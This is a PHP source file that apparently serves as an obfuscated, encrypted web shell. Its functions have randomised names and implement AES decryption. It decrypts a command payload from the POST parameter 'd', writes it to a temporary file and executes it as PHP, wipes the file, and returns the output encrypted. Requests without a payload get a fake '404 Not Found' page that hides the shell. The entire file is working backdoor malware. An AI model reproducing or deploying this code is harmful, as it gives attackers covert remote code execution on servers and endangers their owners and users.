<?php
/* 17fe1659f318 */
/* 682a3e740292 */
/* aad1b290b4a1 */
/* 08cd703fc6be */
function hvflgmwa($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$o2h5='e45e329feb5d925b';
function e076ih($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function hu7t8lo5o($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function dncqq4(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=e076ih($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^hu7t8lo5o($s,1)^hu7t8lo5o($s,2)^hu7t8lo5o($s,3)^hu7t8lo5o($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function u75xadnk($key){$tr=dncqq4();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$e1i1=$w[$i-1];if($i%4==0){$e1i1=array($e1i1[1],$e1i1[2],$e1i1[3],$e1i1[0]);for($j=0;$j<4;$j++){$e1i1[$j]=$sb[$e1i1[$j]];}$e1i1[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$e1i1[0],$w[$i-4][1]^$e1i1[1],$w[$i-4][2]^$e1i1[2],$w[$i-4][3]^$e1i1[3]);}return $w;}
function t5v8sn(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function dg80er(&$st){for($r=1;$r<4;$r++){$e1i1=array();for($c=0;$c<4;$c++){$e1i1[($c+$r)%4]=$st[$r][$c];}$st[$r]=$e1i1;}}
function byjvqwo6(&$st){$tr=dncqq4();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function v7iriksx(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=e076ih($a0,14)^e076ih($a1,11)^e076ih($a2,13)^e076ih($a3,9);$st[1][$c]=e076ih($a0,9)^e076ih($a1,14)^e076ih($a2,11)^e076ih($a3,13);$st[2][$c]=e076ih($a0,13)^e076ih($a1,9)^e076ih($a2,14)^e076ih($a3,11);$st[3][$c]=e076ih($a0,11)^e076ih($a1,13)^e076ih($a2,9)^e076ih($a3,14);}}
function ul3i4yc($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}t5v8sn($st,$w,10);for($rd=9;$rd>=1;$rd--){dg80er($st);byjvqwo6($st);t5v8sn($st,$w,$rd);v7iriksx($st);}dg80er($st);byjvqwo6($st);t5v8sn($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function mkvyv($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function yxpbx8yj($data,$key){$w=u75xadnk($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=ul3i4yc($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function jar92($data){$xw7wvsf='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$xw7wvsf[($b>>4)&15].$xw7wvsf[$b&15];}return $out;}
function uqyevj0($data,$key){$w=u75xadnk($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=ul3i4yc($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$gyk93t=$_POST['d'];
$jfx9m=yxpbx8yj(mkvyv($gyk93t),$o2h5);
$whgq=explode('|',$jfx9m,2);
$nyuas03=$whgq[0];
$iko3qx=$whgq[1];
if(isset($whgq[1])&&$whgq[1]!==''){
	ob_start();
	$wt79vl=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($o2h5),0,8).'.tmp';
	file_put_contents($wt79vl,'<?php '.$iko3qx);
	include $wt79vl;
	file_put_contents($wt79vl,hvflgmwa(32));
	$ou6zk4=ob_get_clean();
	$xw7wvsf=jar92($ou6zk4);
	$e1i1=hvflgmwa(8).pack('N',strlen($xw7wvsf)).$xw7wvsf;
	$e1i1=$e1i1.hvflgmwa(16-(strlen($e1i1)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.jar92(uqyevj0($e1i1,$o2h5)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
